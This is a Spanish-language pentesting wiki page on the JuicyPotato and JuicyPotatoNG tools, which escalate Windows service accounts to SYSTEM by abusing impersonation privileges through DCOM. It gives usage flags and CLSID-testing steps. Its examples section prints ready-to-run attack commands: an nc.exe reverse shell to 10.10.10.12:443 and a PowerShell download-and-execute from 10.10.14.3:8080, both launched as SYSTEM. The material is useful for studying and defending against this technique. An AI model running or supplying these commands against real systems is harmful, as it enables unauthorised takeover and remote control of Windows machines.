# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato es una herramienta obsoleta. Por lo general, funciona en versiones de Windows hasta Windows 10 1803 / Windows Server 2016. Los cambios de Microsoft introducidos a partir de Windows 10 1809 / Server 2019 hicieron que la técnica original dejara de funcionar. Para esas versiones y las posteriores, considera alternativas modernas como PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato y otras. Consulta la página siguiente para ver opciones y usos actualizados.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (abusar de los privilegios de oro) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Una versión mejorada de_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, con un poco de jugo; es decir, **otra herramienta de escalada de privilegios locales, de cuentas de servicio de Windows a NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Puedes descargar JuicyPotato desde [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Notas rápidas sobre compatibilidad

- Funciona de forma fiable hasta Windows 10 1803 y Windows Server 2016 cuando el contexto actual tiene SeImpersonatePrivilege o SeAssignPrimaryTokenPrivilege.
- Microsoft lo bloqueó mediante medidas de seguridad reforzadas en Windows 10 1809 / Windows Server 2019 y versiones posteriores. Para esas versiones, es preferible usar las alternativas enlazadas arriba.

### Resumen <a href="#summary" id="summary"></a>

[**Del archivo README de Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) y sus [variantes](https://github.com/decoder-it/lonelypotato) aprovechan la cadena de escalada de privilegios basada en el [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [servicio](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) que tiene el receptor MiTM en `127.0.0.1:6666` y cuando se cuenta con los privilegios `SeImpersonate` o `SeAssignPrimaryToken`. Durante la revisión de una compilación de Windows, encontramos una configuración en la que `BITS` estaba deshabilitado intencionalmente y el puerto `6666` estaba ocupado.

Decidimos convertir [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) en un arma: **¡Saluda a Juicy Potato!**

> Para conocer la teoría, consulta [Rotten Potato: escalada de privilegios desde cuentas de servicio hasta SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) y sigue la cadena de enlaces y referencias.<sup>[[4]](#references)</sup>

Además de `BITS`, se pueden explotar varios servidores COM. Solo tienen que:

1. poder ser instanciados por el usuario actual, normalmente un «usuario de servicio» con privilegios de suplantación
2. implementar la interfaz `IMarshal`
3. ejecutarse como un usuario con privilegios elevados (SYSTEM, Administrador, …)

Tras realizar algunas pruebas, obtuvimos y probamos una extensa lista de [CLSID interesantes](http://ohpe.it/juicy-potato/CLSID/) en varias versiones de Windows.

### Detalles jugosos <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato te permite:<sup>[[1]](#references)</sup>

- **CLSID de destino** _elige cualquier CLSID que quieras._ [_Aquí_](http://ohpe.it/juicy-potato/CLSID/) _puedes encontrar la lista organizada por sistema operativo._
- **Puerto de escucha COM** _define el puerto de escucha COM que prefieras (en lugar del 6666 codificado de forma fija en el marshalling)_
- **Dirección IP de escucha COM** _vincula el servidor a cualquier IP_
- **Modo de creación de procesos** _según los privilegios del usuario suplantado, puedes elegir entre:_
  - `CreateProcessWithToken` (requiere `SeImpersonate`)
  - `CreateProcessAsUser` (requiere `SeAssignPrimaryToken`)
  - `both`
- **Proceso que se iniciará** _inicia un ejecutable o un script si la explotación tiene éxito_
- **Argumentos del proceso** _personaliza los argumentos del proceso iniciado_
- **Dirección del servidor RPC** _para un método sigiloso, puedes autenticarte en un servidor RPC externo_
- **Puerto del servidor RPC** _útil si quieres autenticarte en un servidor externo y el firewall bloquea el puerto `135`…_
- **Modo de PRUEBA** _principalmente para realizar pruebas, por ejemplo, de CLSID. Crea el DCOM e imprime el usuario del token. Consulta_ [_aquí para probar_](http://ohpe.it/juicy-potato/Test/)

### Uso <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Reflexiones finales <a href="#final-thoughts" id="final-thoughts"></a>

[**Del archivo Readme de juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Si el usuario tiene los privilegios `SeImpersonate` o `SeAssignPrimaryToken`, entonces eres **SYSTEM**.

Es casi imposible impedir el uso indebido de todos estos servidores COM. Podrías plantearte modificar los permisos de estos objetos mediante `DCOMCNFG`, pero buena suerte: será todo un desafío.

La solución real es proteger las cuentas y aplicaciones confidenciales que se ejecutan con cuentas `* SERVICE`. Detener `DCOM` sin duda impediría este exploit, pero podría tener un grave impacto en el sistema operativo subyacente.

De: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## JuicyPotatoNG (2022+)

JuicyPotatoNG vuelve a introducir una escalada local de privilegios al estilo de JuicyPotato en versiones modernas de Windows mediante la combinación de:<sup>[[2]](#references)</sup>
- Resolución DCOM OXID hacia un servidor RPC local en un puerto elegido, evitando el antiguo listener 127.0.0.1:6666 codificado de forma fija.
- Un hook de SSPI para capturar y suplantar la autenticación SYSTEM entrante sin requerir RpcImpersonateClient, lo que también permite usar CreateProcessAsUser cuando solo está presente SeAssignPrimaryTokenPrivilege.
- Trucos para satisfacer las restricciones de activación de DCOM (p. ej., el antiguo requisito de pertenecer al grupo INTERACTIVE al apuntar a las clases PrintNotify / ActiveX Installer Service).

Notas importantes (comportamiento cambiante entre compilaciones):<sup>[[2]](#references)</sup>
- Septiembre de 2022: La técnica inicial funcionaba en los destinos compatibles con Windows 10/11 y Server mediante el «truco de INTERACTIVE».
- Actualización de los autores de enero de 2023: Microsoft bloqueó posteriormente el truco de INTERACTIVE. Un CLSID diferente ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) vuelve a permitir la explotación, pero, según su publicación, solo en Windows 11 / Server 2022.

Uso básico (más opciones en la ayuda):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Si el objetivo es Windows 10 1809 / Server 2019, donde JuicyPotato clásico está parcheado, es preferible usar las alternativas enlazadas al principio (RoguePotato, PrintSpoofer, EfsPotato/GodPotato, etc.). NG puede ser útil en algunos casos, según la compilación y el estado del servicio.

## <span class="translation-source-anchor" id="examples"></span>Ejemplos

Nota: Visita [esta página](https://ohpe.it/juicy-potato/CLSID/) para consultar una lista de CLSID que puedes probar.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Obtener una shell inversa con nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Shell inversa de PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Iniciar un nuevo CMD (si tienes acceso RDP)

![Shell inversa de PowerShell - Iniciar un nuevo CMD (si tienes acceso RDP): Iniciar un nuevo CMD (si tienes acceso RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Problemas con los CLSID

A menudo, el CLSID predeterminado que utiliza JuicyPotato **no funciona** y el exploit falla. Por lo general, hay que intentarlo varias veces para encontrar un **CLSID que funcione**. Para obtener una lista de CLSID que probar en un sistema operativo específico, visita esta página:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Comprobar los CLSID**

Primero, necesitarás algunos ejecutables además de juicypotato.exe.

Descarga [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) y cárgalo en tu sesión de PS; luego descarga y ejecuta [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Ese script creará una lista de posibles CLSID para probar.

Luego descarga [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(cambia la ruta a la lista de CLSID y al ejecutable de juicypotato) y ejecútalo. Empezará a probar todos los CLSID y **cuando cambie el número del puerto, significará que el CLSID ha funcionado**.

**Comprueba** los CLSID que funcionan **con el parámetro -c**

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [README de Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Dar una segunda oportunidad a JuicyPotato: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Página del proyecto Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato: escalada de privilegios desde cuentas de servicio hasta SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
